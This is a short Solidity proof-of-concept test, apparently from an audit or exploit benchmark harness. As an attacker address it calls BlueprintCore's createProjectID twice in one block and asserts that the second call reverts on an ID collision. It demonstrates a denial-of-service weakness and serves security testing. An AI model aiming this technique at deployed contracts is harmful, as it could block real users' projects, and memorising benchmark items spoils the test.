// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_534_L00_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        address attacker = address(0xA77AC4E);
        _attacker(attacker);

        bytes memory data = abi.encodeCall(BlueprintCore.createProjectID, ());

        vm.prank(attacker);
        (bool okBefore, ) = _probe("createProjectID_sameBlock", address(blueprint), data);
        assertTrue(okBefore, "first createProjectID should succeed");

        vm.prank(attacker);
        (bool okAfter, ) = _probe("createProjectID_sameBlock", address(blueprint), data);
        assertFalse(okAfter, "second createProjectID in same block should revert due to ID collision");
    }
}
